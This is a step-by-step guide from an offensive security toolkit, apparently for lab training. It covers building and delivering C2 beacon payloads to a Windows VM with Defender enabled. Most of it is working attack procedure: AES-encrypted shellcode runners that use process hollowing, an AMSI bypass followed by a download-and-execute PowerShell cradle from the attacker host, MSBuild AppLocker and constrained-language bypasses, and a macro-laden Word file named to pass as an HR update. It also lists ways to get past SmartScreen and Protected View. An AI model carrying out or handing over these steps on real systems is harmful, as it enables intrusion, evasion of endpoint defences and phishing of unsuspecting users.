# Quick Test Guide — Physical Steps

Practical "do this, then this" guide for the 5 most important payloads.
For full test matrix and theory, see `PAYLOAD_TESTS.md`. For VBA detail,
see `payloads/vba_macros/SESSION4_GUIDE.md`.

**Variables used below — set before each test:**
```bash
KALI_IP=192.168.45.175               # change to your Kali IP (ip a)
PASS=$(python3 -c "import secrets; print(secrets.token_urlsafe(16))")
echo "$PASS"                          # WRITE THIS DOWN — you'll need it twice
```

---

## 1. Getting Files to the Windows VM

Pick one. They're listed fastest → most-reliable.

### A. Drag and drop (VMware Tools installed)

```
Windows Explorer ←──drag──── Kali file manager
# If drag-and-drop is greyed out: VMware Tools not installed in the VM.
# Install with: VM menu → Install VMware Tools → reboot Windows guest.
```

### B. Python HTTP server (most reliable)

```bash
# Kali — serve everything in payload-output (compiled binaries land here)
cd ~/Desktop/AA-osep_toolkit_docker/docker/payload-output
python3 -m http.server 8080

# Verify reachable from Windows
# (Windows side) curl http://$KALI_IP:8080/  → should show file listing
```

On Windows:
- **Edge:** open `http://KALI_IP:8080/` → click file → "Keep" if SmartScreen warns
- **PowerShell:** `iwr http://KALI_IP:8080/test05.exe -OutFile C:\Users\Public\test05.exe`
- **CMD:** `certutil -urlcache -f http://KALI_IP:8080/test05.exe C:\Users\Public\test05.exe`

### C. SMB share (when HTTP is firewalled)

```bash
# Kali
cd ~/Desktop/AA-osep_toolkit_docker/docker/payload-output
sudo impacket-smbserver share . -smb2support -username test -password test
```

```cmd
:: Windows
net use Z: \\KALI_IP\share /user:test test
copy Z:\test05.exe C:\Users\Public\test05.exe
:: Or just run it directly:
\\KALI_IP\share\test05.exe
```

### D. Adaptix `upload` (when you already have a beacon)

```
upload /home/kali/Desktop/AA-osep_toolkit_docker/docker/payload-output/test05.exe C:\Users\Public\test05.exe
```

---

## 2. Compile a Payload (one-time per payload)

Every test that needs a fresh binary follows this 6-step recipe.

```bash
# 1. Open the payload-builder shell
cd ~/Desktop/AA-osep_toolkit_docker/docker
./scripts/payload-shell.sh
# You're now inside the container. /payloads, /input, /output are mounted.

# 2. Generate a fresh AES password (paste output into the .cs file later)
PASS=$(python3 -c "import secrets; print(secrets.token_urlsafe(16))")
echo "Password for this build: $PASS"

# 3. Generate Adaptix shellcode (in the Adaptix GUI):
#    Listeners → confirm an HTTP listener bound to your KALI_IP
#    Agents    → Generate → BeaconHTTP → Format: Shellcode (Raw) → save as agent.bin
#    Move it onto the host:
mv ~/Downloads/agent.bin ~/Desktop/AA-osep_toolkit_docker/docker/payload-input/agent.bin

# 4. AES-encode the shellcode (inside the payload-shell)
encode-shellcode aes /input/agent.bin "$PASS"
# Output prints FOUR values — copy them into the runner:
#   aesPassword       (the $PASS you just used)
#   aesSalt           (16 bytes, base64)
#   aesIV             (16 bytes, base64)
#   encryptedShellcode (the byte array — long)

# 5. Edit the runner — paste the four values into the marked fields
nano /payloads/shellcode_runners/05_aes_process_hollowing.cs
# Search for: aesPassword, aesSalt, aesIV, encryptedShellcode

# 6. Compile
compile-cs /payloads/shellcode_runners/05_aes_process_hollowing.cs
# Binary lands at: /output/05_aes_process_hollowing.exe
# Outside the container that's:
#   ~/Desktop/AA-osep_toolkit_docker/docker/payload-output/05_aes_process_hollowing.exe
exit                                  # leave the payload-shell
```

> **Padding is invalid** error on the Windows side = one of the four pasted
> values is wrong. Re-encode and re-paste carefully.

---

## 3. Create a Word Macro Payload (.docm)

Done **on the Windows VM**, not on Kali.

```
1. Open Word.
2. File → Save As → choose location → "Save as type" = "Word Macro-Enabled
   Document (*.docm)". Name it innocuously (e.g., HR_Update.docm).
3. Press Alt+F11 → opens VBA editor.
4. Insert → Module (must be a module, not "ThisDocument", for AutoOpen
   to fire when the doc opens).
5. Paste the entire contents of:
      payloads/vba_macros/vba_runner_aes.vba          (self-contained)
   OR payloads/vba_macros/vba_runner_wmi_dechain.vba  (WMI parent de-chain)
6. AES shellcode array — generate it on Kali first:
      cd ~/Desktop/AA-osep_toolkit_docker/payloads/encoders
      python3 aes_encoder.py /tmp/agent.bin -p "$PASS" -o vba
   Copy the printed array + crypto params into the matching slots in the VBA.
7. Update the LHOST/URL inside the VBA to your $KALI_IP.
8. Ctrl+S, then close Word entirely.
9. Reopen the .docm → "Enable Content" prompt appears in the yellow bar →
   click it. Macro fires.

If "Protected View" blocks the Enable Content button:
  File → Info → "Enable Editing"
  (or: right-click the file → Properties → tick "Unblock" → OK)

If macros are disabled by policy ("Macros have been disabled"):
  File → Options → Trust Center → Trust Center Settings → Macro Settings →
  "Enable VBA macros" (test VM only — never in production)
```

---

## 4. Testing the 5 Critical Payloads

### 4a. Test 5 — AES Process Hollowing (the workhorse)

**Goal:** beacon as a child of `services.exe`, process name `svchost.exe`.

```
[Kali]
1. Adaptix client → confirm HTTP listener on $KALI_IP:80 (or 443)
2. Generate shellcode: Agents → Generate → BeaconHTTP → Shellcode → agent.bin
3. mv agent.bin docker/payload-input/agent.bin
4. cd docker && ./scripts/payload-shell.sh
5. PASS=$(python3 -c "import secrets; print(secrets.token_urlsafe(16))"); echo $PASS
6. encode-shellcode aes /input/agent.bin "$PASS"
7. nano /payloads/shellcode_runners/05_aes_process_hollowing.cs
   → paste aesPassword, aesSalt, aesIV, encryptedShellcode
8. compile-cs /payloads/shellcode_runners/05_aes_process_hollowing.cs
9. exit
10. cd payload-output && python3 -m http.server 8080

[Windows VM — clean-defender-on snapshot]
11. Edge → http://KALI_IP:8080/ → download 05_aes_process_hollowing.exe
12. Double-click. Console flashes briefly.

[Kali]
13. Adaptix → Sessions → new row should appear in 5–7 seconds.
14. Right-click session → Console → run: whoami, hostname, getpid, ps
15. ps output: beacon process is "svchost.exe" with parent "services.exe" ✓
```

### 4b. Test 8 — AMSI Bypass (`01_amsi_initfailed.ps1`)

**Goal:** disable AMSI in the current PS session so subsequent scripts run.

```
[Kali]
1. cd ~/Desktop/AA-osep_toolkit_docker/payloads/amsi_bypasses
2. python3 -m http.server 8080

[Windows VM]
3. Open powershell.exe as a regular user (NOT ISE — AMSI behaves differently).
4. Verify AMSI is alive — paste:
      'amsiutils'
   Expected: "This script contains malicious content..." (red error).

5. Pull bypass and dot-source it:
      iwr http://KALI_IP:8080/01_amsi_initfailed.ps1 -OutFile $env:TEMP\b.ps1
      . $env:TEMP\b.ps1

6. Re-test:
      'amsiutils'
   Expected: just prints "amsiutils" — no error. PASS.

7. Now any payload pasted into THIS session bypasses AMSI:
      iex (iwr http://KALI_IP:8080/ps_aes_runner.ps1).Content
   → should give a beacon callback.

If the bypass itself triggers AMSI: try 02_amsi_context.ps1 or 03_amsi_patch.ps1.
```

### 4c. Test 13 — MSBuild AppLocker Bypass (`applocker_msbuild.csproj`)

**Goal:** code execution via signed MSBuild.exe even when AppLocker blocks EXEs.

```
[Kali — payload-shell]
1. cd ~/Desktop/AA-osep_toolkit_docker/docker && ./scripts/payload-shell.sh
2. Generate shellcode + AES-encode (same as Test 5 steps 5–6).
3. nano /payloads/applocker_bypass/applocker_msbuild.csproj
   → paste the AES values into the <Code> block (search for the marked spot).
4. cp /payloads/applocker_bypass/applocker_msbuild.csproj /output/runner.csproj
5. exit
6. cd docker/payload-output && python3 -m http.server 8080

[Windows VM]
7. (One-time) Verify AppLocker is enforcing — try running a normal EXE
   from C:\Users\Public — should be blocked by AppLocker.
8. Pull the .csproj:
      iwr http://KALI_IP:8080/runner.csproj -OutFile C:\Users\Public\runner.csproj
9. Run via MSBuild (signed, AppLocker-allowed):
      C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe C:\Users\Public\runner.csproj

[Kali]
10. Sessions tab → new beacon. Parent process: MSBuild.exe.
```

### 4d. Test 18 — MSBuild + CLM Combo (`clm_bypass_msbuild.csproj`)

**Goal:** run PowerShell-equivalent code under both AppLocker AND CLM.

```
[Windows VM — enable CLM first, BEFORE this test]
1. Open admin PowerShell (one-time setup):
      [Environment]::SetEnvironmentVariable('__PSLockdownPolicy', '4', 'Machine')
2. Reboot the VM.
3. Open powershell.exe → verify CLM is on:
      $ExecutionContext.SessionState.LanguageMode
   Expected: ConstrainedLanguage. (If FullLanguage, reboot didn't take.)
4. Take a snapshot here: "clean-defender-on-CLM-on" — reuse for all CLM tests.

[Kali]
5. Same payload-shell flow as Test 13, but use:
      /payloads/powershell_runners/clm_bypass_msbuild.csproj

[Windows VM]
6. Pull the .csproj (HTTP / SMB / drag-drop — your choice).
7. Run:
      C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe clm_bypass_msbuild.csproj

8. Verify FullLanguage was achieved inside the project:
   The .csproj logs to console — look for "LanguageMode: FullLanguage" or
   wait for the Adaptix beacon callback (means full code ran).

[Cleanup when done with CLM tests]
9. Remove the env var, reboot:
      [Environment]::SetEnvironmentVariable('__PSLockdownPolicy', $null, 'Machine')
```

### 4e. Test 22 — VBA WMI De-chain (`vba_runner_wmi_dechain.vba`)

**Goal:** beacon parent is `WmiPrvSE.exe`, NOT `winword.exe`.

```
[Kali]
1. Generate shellcode (Adaptix GUI) → agent.bin → docker/payload-input/
2. cd ~/Desktop/AA-osep_toolkit_docker/payloads/encoders
3. python3 aes_encoder.py /home/kali/Desktop/AA-osep_toolkit_docker/docker/payload-input/agent.bin -p "$PASS" -o powershell
   → save the resulting AES-encoded PS payload as staged.ps1
4. cp staged.ps1 ~/Desktop/AA-osep_toolkit_docker/docker/payload-output/staged.ps1
5. Also place ps_runner_cradle.ps1 in payload-output (the WMI macro
   downloads it). Edit cradle: set $url to http://$KALI_IP:8080/staged.ps1
6. cd ~/Desktop/AA-osep_toolkit_docker/docker/payload-output && python3 -m http.server 8080

[Windows VM]
7. Open Word → save as HR_Update.docm (Macro-Enabled).
8. Alt+F11 → Insert → Module → paste vba_runner_wmi_dechain.vba.
9. Edit two values inside the VBA:
      LHOST = "KALI_IP"
      cradleURL = "http://KALI_IP:8080/ps_runner_cradle.ps1"
10. Save (Ctrl+S), close Word fully.
11. Reopen HR_Update.docm → Enable Content (yellow bar).
12. Word may flash — that's the WMI spawn happening.

[Kali]
13. Sessions → new beacon arrives.
14. In the beacon console:
      ps
      getpid
    Confirm: parent process is WmiPrvSE.exe (NOT winword.exe). ✓
    If parent is winword.exe → de-chain didn't work. Check that the macro
    is calling Win32_Process.Create via GetObject("winmgmts:..."),
    not directly Shell()/CreateObject("WScript.Shell").
```

---

## 5. Snapshot Workflow (do this religiously)

```
BEFORE every single test:
  VMware Workstation/Fusion → VM menu → Snapshot → Revert to "clean-defender-on"
  Wait for Windows to fully boot and the desktop to settle (~30s).
  Verify Defender is on:
    Get-MpComputerStatus | Select RealTimeProtectionEnabled, AntivirusSignatureVersion
  Note the AntivirusSignatureVersion → log it with the result.

DURING test:
  Run ONE payload. That's it. Don't try variants in the same boot.

AFTER test:
  Append to PAYLOAD_TESTS.md "Results log template" — date, sig version, PASS/FAIL, notes.
  Revert. Do not save the post-test state — it's contaminated.

WHY: Defender's behaviour engine learns from blocks. A caught payload
in run N adjusts heuristics for run N+1. You'll get false negatives /
flaky results unless you revert.
```

**One-time snapshot list to take after VM build:**
1. `clean-defender-on` — Defender on, real-time on, sample submission off
2. `clean-defender-on-CLM-on` — same as above + `__PSLockdownPolicy=4`
3. `clean-defender-on-applocker-on` — same + AppLocker default Deny rules

---

## 6. What Success Looks Like

```
[Adaptix client — Sessions tab]
  ✓ A new row appears within 5–7 seconds of running the payload.
    Columns populate: Computer, User, PID, Internal IP, Last seen.

[Right-click session → Open Console]
  ✓ Type each of these and confirm real output:
      whoami         → e.g.  WIN10\testuser
      hostname       → e.g.  WIN10
      pwd            → e.g.  C:\Users\testuser
      getpid         → numeric PID matches Task Manager
      ps             → process tree as expected (svchost / WmiPrvSE / MSBuild)

  → All four sane values = PASS.

[Failure modes]
  ✗ No session in 30 seconds:
      - Defender popped a "Threat found" toast → caught (FAIL)
      - No toast either → bad shellcode / bad listener / firewall
        Test the listener:  curl http://$KALI_IP:80/  on Kali itself
        Test from Windows:  curl http://KALI_IP:80/   on the VM
  ✗ Session arrives but dies in <60s:
      - EDR memory scan caught it post-execution.
      - Try a different runner (Test 4 instead of 5, or AES variant).
  ✗ Session arrives but `whoami` hangs:
      - Process is alive, beacon I/O is not. Check listener address in shellcode
        matches what you set. Regenerate shellcode.
```

---

## Quick Failure Triage

| Symptom | First thing to check |
|---|---|
| `Padding is invalid` on Windows | One of the 4 AES values pasted wrong. Re-encode + re-paste. |
| Defender toast appears immediately | Reused key from previous test. Generate new `$PASS`, recompile. |
| `compile-cs` fails: `error CS1056` | Smart quotes in pasted code. Re-edit with `nano`, not a GUI editor. |
| `MSBuild.exe is not recognized` | Use full path: `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe` |
| Beacon parent is winword.exe (Test 22) | VBA called Shell/CreateObject directly. Verify it uses GetObject("winmgmts:..."). |
| AMSI bypass logs "amsiInitFailed" but `'amsiutils'` still blocks | Bypass was caught. Try `02_amsi_context.ps1` or `03_amsi_patch.ps1`. |
| Drag-and-drop greyed out | Install VMware Tools in the guest, reboot. |
| Edge / SmartScreen blocks the .exe download | Click "..." → Keep → Keep anyway. Or right-click downloaded file → Properties → Unblock. |
